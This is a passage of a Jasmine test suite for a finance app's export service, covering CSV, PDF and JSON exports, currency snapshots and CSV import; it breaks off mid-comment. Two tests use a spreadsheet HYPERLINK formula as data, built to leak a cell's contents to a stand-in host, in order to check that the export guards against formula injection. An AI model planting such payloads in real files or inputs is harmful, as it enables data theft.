import { signal } from '@angular/core';
import { TestBed } from '@angular/core/testing';
import {
  BACKUP_SCHEMA_VERSION,
  BACKUP_SECTIONS,
  ExportData,
  ExportService,
  NOT_IN_BACKUP,
  ReportData,
} from './export.service';
import { DELETION_STEPS } from './account-deletion.service';
import { NOT_A_RECORD_KIND } from './stored-data.service';
import { CategoryService } from './category.service';
import { CurrencyService } from './currency.service';
import { TranslationService } from './translation.service';
import { FirestoreService } from './firestore.service';
import { AuthService } from './auth.service';
import { MockFirestoreService } from './testing/mock-firestore.service';
import { MockAuthService, createMockUser } from './testing/mock-auth.service';
import { createTransaction, createCategory, createCategoryHierarchy, createRecurring } from './testing/test-data';
import { consoleLines, expectEveryHeldLineRead, quietConsole } from './testing/console-quiet';
import { parseCsvRows } from '../utils/csv.utils';
import { Timestamp } from '@angular/fire/firestore';
import type { Transaction } from '../../models';

class MockTranslationService {
  currentLocale = signal('en');

  getIntlLocale(): string {
    return 'en-US';
  }

  t(key: string): string {
    // Simulate translation by returning mapped values for known keys
    const translations: Record<string, string> = {
      'categoryNames.food': 'Food & Drinks',
      'categoryNames.restaurants': 'Restaurants',
      'categoryNames.groceries': 'Groceries',
      'categoryNames.transport': 'Transportation',
      'categoryNames.salary': 'Salary',
      'common.unknownCategory': '不明'
    };
    return translations[key] ?? key;
  }
}

describe('ExportService', () => {
  let service: ExportService;
  let categoryService: CategoryService;
  let currencyService: CurrencyService;
  let fetchSpy: jasmine.Spy;
  let offline: Error;
  let consoleWarn: jasmine.Spy;

  /** How the warning a PDF prints for its missing CJK font starts. */
  const FONT_FAILED = 'Error loading font from ';

  /** That warning, as a PDF prints it once the suite-wide fetch rejection keeps its CJK font away. */
  const fontNeverArrived = () =>
    [jasmine.stringMatching(/^Error loading font from https:\/\/fonts\.gstatic\.com\/\S+\.ttf:$/), offline];

  beforeEach(() => {
    // The real CurrencyService starts a rates refresh in its constructor; on
    // CI runners the fetch can succeed and write cached rates through the
    // Firestore mock mid-test. Reject it so specs stay deterministic.
    offline = new Error('network disabled in specs');
    fetchSpy = spyOn(window, 'fetch').and.rejectWith(offline);
    // One spy for every describe below: each PDF case expects the warning
    // its missing font prints, and any other line still prints.
    consoleWarn = quietConsole('warn', [FONT_FAILED]);

    TestBed.configureTestingModule({
      providers: [
        ExportService,
        CategoryService,
        CurrencyService,
        { provide: TranslationService, useClass: MockTranslationService },
        { provide: FirestoreService, useClass: MockFirestoreService },
        { provide: AuthService, useClass: MockAuthService }
      ]
    });

    service = TestBed.inject(ExportService);
    categoryService = TestBed.inject(CategoryService);
    currencyService = TestBed.inject(CurrencyService);

    // CategoryService clears its own signal the moment it sees no signed-in
    // user (its signed-out reset effect), which fires on the microtask queue
    // rather than synchronously — so a category set below survives a
    // synchronous read (export's) but is gone by the time an awaited one
    // (import's) runs, unless a user is signed in first.
    (TestBed.inject(AuthService) as unknown as MockAuthService).setMockUser(createMockUser());

    // Set up test categories
    categoryService.categories.set(createCategoryHierarchy());

    // Set up exchange rates
    currencyService.exchangeRates.set(new Map([
      ['USD', 1],
      ['EUR', 0.92]
    ]));
  });

  // A font warning is held back in every case, so one the case never read fails it.
  afterEach(() => expectEveryHeldLineRead(consoleWarn));

  describe('exportToCSV', () => {
    it('writes no share key in either format', async () => {
      const shared = createTransaction({ sharedWith: ['households/h1'] });

      for (const format of ['detailed', 'summary'] as const) {
        const content = await service.exportToCSV([shared], { format }).text();

        expect(content).withContext(format).not.toContain('households/');
        expect(content.toLowerCase()).withContext(format).not.toContain('shared');
      }
    });

    it('names every detailed column in the header', async () => {
      const blob = service.exportToCSV([createTransaction()]);

      const headerLine = (await blob.text()).split('\n')[0];

      expect(headerLine.split(',')).toEqual([
        'Date', 'Type', 'Category', 'Description', 'Amount', 'Currency',
        'Amount (Base)', 'Note', 'Tags', 'Location', 'Period', 'Recurring'
      ]);
    });

    it('should include transaction data', (done) => {
      const transaction = createTransaction({
        description: 'Test Transaction',
        amount: 100,
        type: 'expense'
      });
      const blob = service.exportToCSV([transaction]);

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        expect(content).toContain('Test Transaction');
        expect(content).toContain('100');
        expect(content).toContain('expense');
        done();
      };
      reader.readAsText(blob);
    });

    it('should escape commas in description', (done) => {
      const transaction = createTransaction({
        description: 'Food, Drinks, and More'
      });
      const blob = service.exportToCSV([transaction]);

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        expect(content).toContain('"Food, Drinks, and More"');
        done();
      };
      reader.readAsText(blob);
    });

    // The Date column is a local calendar day: it must match what the app
    // displays in every zone, not the UTC rendering of the same instant.
    // Each of these is red in one hemisphere only, which is why this file
    // runs under both offsets in CI (test:dates).
    it('writes the calendar day the user picked, not its UTC rendering', async () => {
      const transaction = createTransaction({
        date: Timestamp.fromDate(new Date(2026, 7, 1))
      });

      const content = await service.exportToCSV([transaction]).text();

      expect(content.split('\n')[1].startsWith('2026-08-01,')).toBeTrue();
    });

    it('keeps a late-evening transaction on its local day', async () => {
      const transaction = createTransaction({
        date: Timestamp.fromDate(new Date(2026, 6, 31, 22, 0))
      });

      const content = await service.exportToCSV([transaction]).text();

      expect(content.split('\n')[1].startsWith('2026-07-31,')).toBeTrue();
    });

    it('round-trips its own export to the same local day', async () => {
      const transaction = createTransaction({
        date: Timestamp.fromDate(new Date(2026, 7, 1))
      });

      const blob = service.exportToCSV([transaction]);
      const file = new File([blob], 'roundtrip.csv', { type: 'text/csv' });
      const result = await service.importFromCSV(file);

      expect(result.length).toBe(1);
      expect(result[0].date.getFullYear()).toBe(2026);
      expect(result[0].date.getMonth()).toBe(7);
      expect(result[0].date.getDate()).toBe(1);
    });

    it('emits the location name in its own cell and an empty one without it', async () => {
      // Distinct pinned dates: the export sorts rows date-descending, and two
      // now() fixtures only keep their insertion order when both land in the
      // same millisecond — a coin-flip that made this spec flaky.
      const transactions = [
        createTransaction({
          description: 'With location',
          date: Timestamp.fromDate(new Date(2026, 6, 2)),
          location: { name: 'Aoyama, Market', lat: 35.66, lng: 139.71 },
        }),
        createTransaction({
          description: 'Without location',
          date: Timestamp.fromDate(new Date(2026, 6, 1)),
        }),
      ];
      const blob = service.exportToCSV(transactions);

      // Asserted on the cell, not the end of the line: pinning the tail is
      // what made this break when Period and Recurring were appended.
      const rows = parseCsvRows(await blob.text());
      const locationCol = rows[0].indexOf('Location');

      // Name only — the coordinates stay out of the CSV.
      expect(rows[1][locationCol]).toBe('Aoyama, Market');
      expect(rows[1].join(',')).not.toContain('35.66');
      expect(rows[2][locationCol]).toBe('');
    });

    it('should apply date range filter', () => {
      const now = new Date();
      const oldDate = new Date(now.getFullYear() - 1, 0, 1);
      const recentDate = new Date();

      const transactions = [
        createTransaction({ date: Timestamp.fromDate(oldDate) }),
        createTransaction({ date: Timestamp.fromDate(recentDate) })
      ];

      const startDate = new Date(now.getFullYear(), 0, 1);
      const endDate = new Date();

      const blob = service.exportToCSV(transactions, {
        dateRange: { start: startDate, end: endDate }
      });

      // The blob should only contain the recent transaction
      expect(blob.size).toBeGreaterThan(0);
    });

    it('keeps the summary format at five columns', async () => {
      const blob = service.exportToCSV([createTransaction()], { format: 'summary' });

      const headerLine = (await blob.text()).split('\n')[0];

      // Summary is the at-a-glance format and is lossy on purpose: it already
      // drops description, note, tags and location, so carrying Period would
      // not make it round-trip — it would only cost it its shape.
      expect(headerLine.split(',').length).toBe(5); // Date, Type, Category, Amount, Currency
      expect(headerLine).not.toContain('Period');
      expect(headerLine).not.toContain('Recurring');
    });

    it('should translate category names using translation keys', (done) => {
      // Create a category with a translation key as name
      const categoryWithTranslationKey = createCategory({
        id: 'food_test',
        name: 'categoryNames.food', // Translation key
        type: 'expense'
      });
      categoryService.categories.set([categoryWithTranslationKey]);

      const transaction = createTransaction({
        categoryId: 'food_test'
      });
      const blob = service.exportToCSV([transaction]);

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        // Should contain translated name, not the translation key
        expect(content).toContain('Food & Drinks');
        expect(content).not.toContain('categoryNames.food');
        done();
      };
      reader.readAsText(blob);
    });

    it('names a missing category in the reader\'s language', (done) => {
      categoryService.categories.set([]);

      const transaction = createTransaction({
        categoryId: 'non_existent_category'
      });
      const blob = service.exportToCSV([transaction]);

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        expect(content).toContain('不明');
        expect(content).not.toContain('Unknown');
        done();
      };
      reader.readAsText(blob);
    });

    it('names a missing category in the reader\'s language in the summary format', async () => {
      categoryService.categories.set([]);

      const content = await service
        .exportToCSV([createTransaction({ categoryId: 'non_existent_category' })], { format: 'summary' })
        .text();

      expect(content).toContain('不明');
      expect(content).not.toContain('Unknown');
    });

    it('should translate category names in summary format', (done) => {
      const categoryWithTranslationKey = createCategory({
        id: 'transport_test',
        name: 'categoryNames.transport',
        type: 'expense'
      });
      categoryService.categories.set([categoryWithTranslationKey]);

      const transaction = createTransaction({
        categoryId: 'transport_test'
      });
      const blob = service.exportToCSV([transaction], { format: 'summary' });

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        expect(content).toContain('Transportation');
        expect(content).not.toContain('categoryNames.transport');
        done();
      };
      reader.readAsText(blob);
    });

    it('escapes a comma in a category name', async () => {
      categoryService.categories.set([createCategory({
        id: 'food_test',
        name: 'Food, Drinks & More',
        type: 'expense'
      })]);
      const blob = service.exportToCSV([createTransaction({ categoryId: 'food_test' })]);

      const rows = parseCsvRows(await blob.text());

      // The row keeps its column count: an unescaped comma here shifted every
      // later cell, and Location fell off the end.
      expect(rows[1].length).toBe(rows[0].length);
      expect(rows[1][rows[0].indexOf('Category')]).toBe('Food, Drinks & More');
    });

    it('escapes a comma in a tag', async () => {
      const blob = service.exportToCSV([createTransaction({
        tags: ['groceries, bulk', 'reimbursable']
      })]);

      const rows = parseCsvRows(await blob.text());

      expect(rows[1].length).toBe(rows[0].length);
      expect(rows[1][rows[0].indexOf('Tags')]).toBe('groceries, bulk; reimbursable');
    });

    it('keeps a note containing a newline in a single row', async () => {
      const blob = service.exportToCSV([createTransaction({
        note: 'first line\nsecond line'
      })]);

      const rows = parseCsvRows(await blob.text());

      expect(rows.length).toBe(2);
      expect(rows[1][rows[0].indexOf('Note')]).toBe('first line\nsecond line');
    });

    it('guards a description the receipt scanner wrote as a formula', async () => {
      const blob = service.exportToCSV([createTransaction({
        description: '=HYPERLINK("http://x/?d="&A1,"receipt")'
      })]);

      const content = await blob.text();

      // A spreadsheet opening this must see text, not a live formula.
      expect(content).toContain('\'=HYPERLINK');
      expect(content).not.toContain(',=HYPERLINK');
    });

    it('leaves the amount columns numeric so a spreadsheet still sums them', async () => {
      const blob = service.exportToCSV([createTransaction({ amount: 45, amountInBaseCurrency: 45 })]);

      const rows = parseCsvRows(await blob.text());

      expect(rows[1][rows[0].indexOf('Amount')]).toBe('45');
      expect(rows[1][rows[0].indexOf('Amount (Base)')]).toBe('45');
    });

    it('writes the period and recurrence on a row that has them', async () => {
      const transactions = [
        createTransaction({
          date: Timestamp.fromDate(new Date(2026, 6, 2)),
          period: 'monthly',
          isRecurring: true
        }),
        createTransaction({ date: Timestamp.fromDate(new Date(2026, 6, 1)) }),
      ];
      const blob = service.exportToCSV(transactions);

      const rows = parseCsvRows(await blob.text());
      const periodCol = rows[0].indexOf('Period');
      const recurringCol = rows[0].indexOf('Recurring');

      expect(rows[1][periodCol]).toBe('monthly');
      expect(rows[1][recurringCol]).toBe('true');
      expect(rows[2][periodCol]).toBe('');
      expect(rows[2][recurringCol]).toBe('');
    });
  });

  describe('exportToPDF', () => {
    // The renderer is loaded at the call site rather than imported at module
    // scope, so this is the spec that proves the load actually happens. The
    // suite-wide fetch rejection also stands in for an offline user: the CJK
    // font never arrives and the report must still render on helvetica.
    function createReport() {
      const categories = createCategoryHierarchy();
      return {
        title: 'Report',
        period: 'July 2026',
        transactions: [createTransaction({ description: 'Lunch, with a comma' })],
        summary: {
          income: 1000,
          expense: 250,
          balance: 750,
          transactionCount: 1,
          byCategory: [{ categoryId: categories[0].id!, total: 250 }],
        },
        categories,
        currency: 'USD',
      };
    }

    it('produces a pdf blob even when the cjk font fetch fails', async () => {
      const blob = await service.exportToPDF(createReport());

      expect(blob.size).toBeGreaterThan(0);
      const head = new TextDecoder().decode((await blob.arrayBuffer()).slice(0, 5));
      expect(head).withContext('the renderer loadJsPdf imports at the call site wrote a pdf').toBe('%PDF-');
      expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived()]);
    });

    // #438 P4: the PDF ranks a copy of the summary, so the caller's array
    // keeps the order it was handed in.
    it("does not sort the caller's summary in place", async () => {
      const report = createReport();
      report.summary.byCategory = [
        { categoryId: 'smaller', total: 50 },
        { categoryId: 'larger', total: 150 },
      ];

      await service.exportToPDF(report);

      expect(report.summary.byCategory.map(row => row.categoryId)).toEqual(['smaller', 'larger']);
      expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived()]);
    });

    // The table promises the ten largest, so the PDF ranks a copy itself
    // rather than trusting every caller to hand it a ranked summary.
    it('prints the ten largest of an unranked summary in order, ties by id', async () => {
      const report = createReport();
      report.transactions = [];
      const totals: [string, number][] = [
        ['c05', 60], ['c11', 5], ['c02', 90], ['c09', 20], ['c07', 40],
        ['c01', 100], ['c10', 10], ['c04', 70], ['c08', 30], ['c03', 70], ['c06', 50],
      ];
      report.categories = totals.map(([id]) =>
        createCategory({ id, name: `Row${id.slice(1)}`, type: 'expense' }));
      report.summary.byCategory = totals.map(([categoryId, total]) => ({ categoryId, total }));
      report.summary.expense = totals.reduce((sum, [, total]) => sum + total, 0);
      const given = report.summary.byCategory.map(row => row.categoryId);

      const blob = await service.exportToPDF(report);

      // On helvetica (the font fetch is rejected suite-wide) jsPDF writes each
      // cell as a literal string, so the content stream reads in table order.
      const printed = [...(await blob.text()).matchAll(/\((Row\d\d)\) Tj/g)].map(m => m[1]);
      expect(printed).toEqual([
        'Row01', 'Row02', 'Row03', 'Row04', 'Row05',
        'Row06', 'Row07', 'Row08', 'Row09', 'Row10',
      ]);
      expect(report.summary.byCategory.map(row => row.categoryId)).toEqual(given);
      expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived()]);
    });
  });

  describe('category summary export', () => {
    /**
     * A rate that is deliberately not the compiled-in default.
     *
     * The suite's usual EUR 0.92 is byte-identical to CurrencyService's
     * built-in fallback table, so a regression that silently converted
     * against the defaults would look green. At 0.5 the two answers differ
     * (200.00 against 108.70) and only the real seeded table produces the
     * expected figure.
     */
    function seedDivergentRates(): void {
      currencyService.exchangeRates.set(new Map([['USD', 1], ['EUR', 0.5]]));
    }

    /**
     * A row written before the base-currency snapshot existed. The model types
     * the snapshot as required, so the row is built whole and the snapshot
     * deleted from it.
     */
    function legacyRow(overrides: Partial<Transaction>): Transaction {
      // The model types the snapshot as required, so a row without one can
      // only be built by removing it after construction.
      const row: Partial<Transaction> = createTransaction(overrides);
      delete row.amountInBaseCurrency;
      delete row.exchangeRate;
      return row as Transaction;
    }

    async function summaryRows(
      transactions: Transaction[],
      baseCurrency = 'USD'
    ): Promise<string[][]> {
      const blob = service.exportCategorySummaryCSV(transactions, baseCurrency);
      return parseCsvRows(await blob.text());
    }

    describe('exportCategorySummaryCSV', () => {
      it('names every column in the header', async () => {
        const rows = await summaryRows([createTransaction()]);

        expect(rows[0]).toEqual(['Type', 'Category', 'Amount', 'Currency', 'Transactions']);
      });

      it('writes one row per category and type, income included', async () => {
        const rows = await summaryRows([
          createTransaction({ type: 'expense', amount: 30, categoryId: 'food_restaurants' }),
          createTransaction({ type: 'expense', amount: 20, categoryId: 'food_restaurants' }),
          createTransaction({ type: 'expense', amount: 80, categoryId: 'food_groceries' }),
          createTransaction({ type: 'income', amount: 900, categoryId: 'employment_salary' }),
        ]);

        const type = rows[0].indexOf('Type');
        const category = rows[0].indexOf('Category');
        const amount = rows[0].indexOf('Amount');
        const count = rows[0].indexOf('Transactions');

        // Income has no grouping of its own anywhere else in the app, so its
        // absence here would be invisible in every other suite.
        expect(rows.length).toBe(4);
        expect(rows.slice(1).map(r => [r[type], r[category], r[amount], r[count]])).toEqual([
          ['expense', 'Groceries', '80.00', '1'],
          ['expense', 'Restaurants', '50.00', '2'],
          ['income', 'Salary', '900.00', '1'],
        ]);
      });

      it('yields two rows for a category used on both sides', async () => {
        const rows = await summaryRows([
          createTransaction({ type: 'expense', amount: 40, categoryId: 'other' }),
          createTransaction({ type: 'income', amount: 40, categoryId: 'other' }),
        ]);

        expect(rows.length).toBe(3);
        expect(rows[1][rows[0].indexOf('Type')]).toBe('expense');
        expect(rows[2][rows[0].indexOf('Type')]).toBe('income');
      });

      it('carries every category rather than the ten largest', async () => {
        const transactions = Array.from({ length: 12 }, (_, i) => createTransaction({
          type: 'expense',
          amount: (i + 1) * 10,
          categoryId: `cat_${i}`,
        }));

        const rows = await summaryRows(transactions);

        // The report PDF slices its category table to ten; this export must
        // not inherit that.
        expect(rows.length).toBe(13);
      });

      it('writes amounts as bare decimals so a spreadsheet still sums them', async () => {
        const rows = await summaryRows([
          createTransaction({ amount: 45, amountInBaseCurrency: 45 }),
        ]);

        const cell = rows[1][rows[0].indexOf('Amount')];
        expect(cell).toBe('45.00');
        expect(Number(cell)).toBe(45);
      });

      it('labels every amount with the base currency it was converted into', async () => {
        seedDivergentRates();

        const rows = await summaryRows([createTransaction({
          currency: 'EUR', amount: 100, amountInBaseCurrency: 150, exchangeRate: 1.5,
        })]);

        expect(rows[1][rows[0].indexOf('Currency')]).toBe('USD');
      });

      it('prefers the write-time snapshot over a live conversion', async () => {
        seedDivergentRates();

        const rows = await summaryRows([createTransaction({
          currency: 'EUR', amount: 100, amountInBaseCurrency: 150, exchangeRate: 1.5,
        })]);

        // Neither the seeded live figure (200.00) nor the compiled-in default's
        // (108.70): only the stored snapshot produces this.
        expect(rows[1][rows[0].indexOf('Amount')]).toBe('150.00');
      });

      it('converts a legacy row without a snapshot at the loaded rate', async () => {
        seedDivergentRates();

        const rows = await summaryRows([legacyRow({ currency: 'EUR', amount: 100 })]);

        expect(rows[1][rows[0].indexOf('Amount')]).toBe('200.00');
      });

      it('guards a category name a user typed as a formula', async () => {
        categoryService.categories.set([createCategory({
          id: 'sneaky',
          name: '=HYPERLINK("http://x/?d="&A1,"receipt")',
          type: 'expense',
        })]);

        const blob = service.exportCategorySummaryCSV(
          [createTransaction({ categoryId: 'sneaky' })], 'USD');
        const text = await blob.text();
        const rows = parseCsvRows(text);

        expect(text).toContain('\'=HYPERLINK');
        // The comma in that name must not shift the two columns behind it.
        expect(rows[1].length).withContext('the comma in the name shifts no column behind it').toBe(rows[0].length);
      });

      it('names a category the account no longer has in the reader\'s language', async () => {
        categoryService.categories.set([]);

        const rows = await summaryRows([createTransaction({ categoryId: 'gone' })]);

        expect(rows[1][rows[0].indexOf('Category')]).toBe('不明');
      });

      it('writes a header-only file for no transactions', async () => {
        const rows = await summaryRows([]);

        expect(rows.length).toBe(1);
      });
    });

    describe('exportCategorySummaryPDF', () => {
      it('renders a pdf on helvetica when the cjk font never arrives', async () => {
        const blob = await service.exportCategorySummaryPDF([
          createTransaction({ type: 'expense', amount: 30, categoryId: 'food_restaurants' }),
          createTransaction({ type: 'income', amount: 900, categoryId: 'employment_salary' }),
        ], 'USD', 'July 2026');

        // The suite-wide fetch rejection stands in for an offline user: the
        // font load must have been attempted and the report render anyway.
        expect(fetchSpy)
          .withContext('the CJK font was asked for before the report fell back to helvetica')
          .toHaveBeenCalledWith(jasmine.stringContaining('fonts.gstatic.com'));
        const head = new TextDecoder().decode((await blob.arrayBuffer()).slice(0, 5));
        expect(head).toBe('%PDF-');
        expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived()]);
      });

      it('renders a pdf for a period with no transactions', async () => {
        const blob = await service.exportCategorySummaryPDF([], 'USD', 'July 2026');

        // Neither table has a body and neither percentage has a denominator.
        const head = new TextDecoder().decode((await blob.arrayBuffer()).slice(0, 5));
        expect(head).toBe('%PDF-');
        expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived()]);
      });

      it('leaves the caller\'s array in the order it was given', async () => {
        // This builder is handed the reports tab's own list and must not
        // reorder it.
        const transactions = [
          createTransaction({ type: 'expense', amount: 10, categoryId: 'food_restaurants' }),
          createTransaction({ type: 'expense', amount: 90, categoryId: 'food_groceries' }),
          createTransaction({ type: 'income', amount: 500, categoryId: 'employment_salary' }),
        ];
        const order = transactions.map(t => t.id);

        await service.exportCategorySummaryPDF(transactions, 'USD', 'July 2026');

        expect(transactions.map(t => t.id))
          .withContext("the reports page's own list, handed over by the export dialog, keeps its order")
          .toEqual(order);
        expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived()]);
      });
    });

    // #429 P1: the export dialog's report PDF used to convert every past
    // transaction at whatever rate was loaded (a live `convert()`), while this
    // summary already read the write-time snapshot through `amountInBase` —
    // so the two PDFs of the same period could print different totals.
    describe('parity with the report PDF', () => {
      it('the report PDF and the summary PDF of one fixture print the same totals', async () => {
        seedDivergentRates();

        const transactions: Transaction[] = [
          createTransaction({
            type: 'expense', amount: 100, currency: 'EUR',
            amountInBaseCurrency: 150, exchangeRate: 1.5, categoryId: 'food_restaurants',
          }),
          createTransaction({
            type: 'income', amount: 200, currency: 'EUR',
            amountInBaseCurrency: 300, exchangeRate: 1.5, categoryId: 'employment_salary',
          }),
        ];

        // The dialog's own totals, computed exactly as export-dialog.component.ts
        // computes them: through amountInBase, never a live convert(). Proven
        // directly against the real CurrencyService rather than through the
        // dialog component, which this suite does not depend on.
        /**
         * The dialog's expense total, summed as ExportDialogComponent sums it,
         * through amountInBase; computed here against the real CurrencyService
         * because this suite does not depend on the dialog.
         */
        const dialogExpense = transactions
          .filter(t => t.type === 'expense')
          .reduce((sum, t) => sum + currencyService.amountInBase(t, 'USD'), 0);
        const dialogIncome = transactions
          .filter(t => t.type === 'income')
          .reduce((sum, t) => sum + currencyService.amountInBase(t, 'USD'), 0);

        // Neither the seeded live rate (200/400) nor the compiled-in default's
        // approximation: only the stamped snapshot produces these.
        expect(dialogExpense).toBe(150);
        expect(dialogIncome).toBe(300);

        const rows = await summaryRows(transactions);
        const typeCol = rows[0].indexOf('Type');
        const amountCol = rows[0].indexOf('Amount');
        const summaryExpense = Number(rows.slice(1).find(r => r[typeCol] === 'expense')?.[amountCol]);
        const summaryIncome = Number(rows.slice(1).find(r => r[typeCol] === 'income')?.[amountCol]);

        expect(summaryExpense).toBe(dialogExpense);
        expect(summaryIncome).toBe(dialogIncome);

        // Both builders render without error over the same fixture —
        // exportCategorySummaryPDF's totals come from the identical
        // categorySummaryTotals() the CSV above was read through.
        const reportData: ReportData = {
          title: 'Report',
          period: 'July 2026',
          transactions,
          summary: {
            income: dialogIncome,
            expense: dialogExpense,
            balance: dialogIncome - dialogExpense,
            transactionCount: transactions.length,
            byCategory: [{ categoryId: 'food_restaurants', total: dialogExpense }],
          },
          categories: createCategoryHierarchy(),
          currency: 'USD',
        };
        const reportBlob = await service.exportToPDF(reportData);
        const summaryBlob = await service.exportCategorySummaryPDF(transactions, 'USD', 'July 2026');

        expect(reportBlob.size).toBeGreaterThan(0);
        expect(summaryBlob.size).toBeGreaterThan(0);
        // Each builder asks for the font on its own, and each is told it is missing.
        expect(consoleLines(consoleWarn, FONT_FAILED)).toEqual([fontNeverArrived(), fontNeverArrived()]);
      });
    });
  });

  describe('exportToJSON', () => {
    it('should create valid JSON', (done) => {
      const transactions = [createTransaction()];
      const categories = createCategoryHierarchy();

      const blob = service.exportToJSON({
        transactions,
        categories,
        exportDate: new Date().toISOString(),
        version: '1.0'
      });

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        const parsed = JSON.parse(content);
        expect(parsed.transactions).toBeDefined();
        expect(parsed.categories).toBeDefined();
        // Bumped when insight snapshots joined the backup. The version had
        // never moved as sections were added, so a schema change was shipping
        // under the same number each time.
        expect(parsed.version).toBe(BACKUP_SCHEMA_VERSION);
        // Last bumped when saved searches, stored answers, the two merchant
        // memories and the import history joined the file.
        expect(parsed.version).toBe('1.5');
        done();
      };
      reader.readAsText(blob);
    });

    it('carries the five collections erasure removes that 1.4 left behind', (done) => {
      // The deletion cascade takes fourteen stored kinds; before 1.5 the file
      // held six of them, so accepting the backup offer and then deleting the
      // account still lost these five for good.
      const blob = service.exportToJSON({
        transactions: [],
        categories: [],
        savedSearches: [{ id: 's-1', query: 'coffee' }] as unknown as ExportData['savedSearches'],
        searchAnswers: [{ id: 'a-1', query: 'how much on coffee' }] as unknown as ExportData['searchAnswers'],
        categoryMemory: [{ merchantKey: 'starbucks', categoryId: 'food_coffee' }] as unknown as ExportData['categoryMemory'],
        tagMemory: [{ merchantKey: 'starbucks', tags: ['coffee'] }] as unknown as ExportData['tagMemory'],
        imports: [{ id: 'i-1', fileName: 'statement.csv' }] as unknown as ExportData['imports'],
        exportDate: new Date().toISOString(),
        version: BACKUP_SCHEMA_VERSION,
      });

      const reader = new FileReader();
      reader.onload = () => {
        const parsed = JSON.parse(reader.result as string);
        expect(parsed.savedSearches.length).toBe(1);
        expect(parsed.searchAnswers.length).toBe(1);
        expect(parsed.categoryMemory.length).toBe(1);
        expect(parsed.tagMemory.length).toBe(1);
        expect(parsed.imports.length).toBe(1);
        done();
      };
      reader.readAsText(blob);
    });

    it('carries no row\'s share keys, and every other field as it was', async () => {
      // A key names a household of this account: meaningless in any other,
      // and a list of the account's memberships in a file meant to be kept.
      const shared = createTransaction({
        id: 'tx-shared',
        note: 'kept',
        sharedWith: ['households/h1', 'households/h2'],
      });
      const privateRow = createTransaction({ id: 'tx-private' });

      const blob = service.exportToJSON({
        transactions: [shared, privateRow],
        categories: [],
        exportDate: new Date().toISOString(),
        version: BACKUP_SCHEMA_VERSION,
      });
      const text = await blob.text();
      const parsed = JSON.parse(text);

      expect(parsed.transactions.map((row: object) => 'sharedWith' in row)).toEqual([false, false]);
      expect(text).not.toContain('households/');
      const expected: Partial<Transaction> = { ...shared };
      delete expected.sharedWith;
      expect(parsed.transactions[0]).toEqual(JSON.parse(JSON.stringify(expected)));
      expect(parsed.transactions[1]).toEqual(JSON.parse(JSON.stringify(privateRow)));
      // A file without share keys is a complete 1.5 file: a restore reads nothing from them.
      expect(parsed.version).toBe('1.5');
    });

    // PIN (passes before the change): the file is the only copy of a rule's
    // salt a restore can read back, and the export strips a key only where it
    // says so, as it does for share keys above. A rule without one stays
    // without one.
    it('carries a rule\'s salt as read', async () => {
      const salted = createRecurring({ id: 'r-salted', salt: 'fedcba9876543210fedcba9876543210' });
      const unsalted = createRecurring({ id: 'r-unsalted' });

      const blob = service.exportToJSON({
        transactions: [],
        categories: [],
        recurring: [salted, unsalted],
        exportDate: new Date().toISOString(),
        version: BACKUP_SCHEMA_VERSION,
      });
      const parsed = JSON.parse(await blob.text());

      expect(parsed.recurring[0].salt).toBe('fedcba9876543210fedcba9876543210');
      expect(parsed.recurring[0]).toEqual(JSON.parse(JSON.stringify(salted)));
      expect('salt' in parsed.recurring[1]).toBeFalse();
    });

    it('leaves the rows it was handed as they were', () => {
      const shared = createTransaction({ sharedWith: ['households/h1'] });

      service.exportToJSON({
        transactions: [shared],
        categories: [],
        exportDate: new Date().toISOString(),
        version: BACKUP_SCHEMA_VERSION,
      });

      expect(shared.sharedWith).toEqual(['households/h1']);
    });

    it('should include export date', (done) => {
      const exportDate = new Date().toISOString();
      const blob = service.exportToJSON({
        transactions: [],
        categories: [],
        exportDate,
        version: '1.0'
      });

      const reader = new FileReader();
      reader.onload = () => {
        const content = reader.result as string;
        const parsed = JSON.parse(content);
        expect(parsed.exportDate).toBeDefined();
        done();
      };
      reader.readAsText(blob);
    });
  });

  describe('CSV parsing (private methods via importFromCSV)', () => {
    // Test parseAmount through the public interface
    it('should parse positive numbers', async () => {
      const csvContent = 'Date,Description,Amount\n2024-01-15,Test,100.50';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(1);
      expect(result[0].amount).toBe(100.50);
    });

    it('should parse negative amounts with minus sign', async () => {
      const csvContent = 'Date,Description,Amount\n2024-01-15,Test,-50.00';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(1);
      // Service stores absolute value, type indicates direction
      expect(result[0].amount).toBe(50);
      expect(result[0].type).toBe('expense');
    });

    it('should parse negative amounts with parentheses', async () => {
      const csvContent = 'Date,Description,Amount\n2024-01-15,Test,(75.00)';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(1);
      // Service stores absolute value, type indicates direction
      expect(result[0].amount).toBe(75);
      expect(result[0].type).toBe('expense');
    });

    // These read a *local* calendar day off the row. They were already correct
    // assertions and already zone-dependent — this one failed under
    // TZ=America/New_York, where `new Date('2024-06-15')` is 14 June — which is
    // why CI runs this file either side of UTC.
    it('should parse YYYY-MM-DD date format', async () => {
      const csvContent = 'Date,Description,Amount\n2024-06-15,Test,100';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(1);
      expect(result[0].date.getFullYear()).toBe(2024);
      expect(result[0].date.getMonth()).toBe(5); // June is month 5
      expect(result[0].date.getDate()).toBe(15);
    });

    it('should parse MM/DD/YYYY date format', async () => {
      const csvContent = 'Date,Description,Amount\n06/15/2024,Test,100';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(1);
      // Month and day too: this branch is deliberately left to the platform,
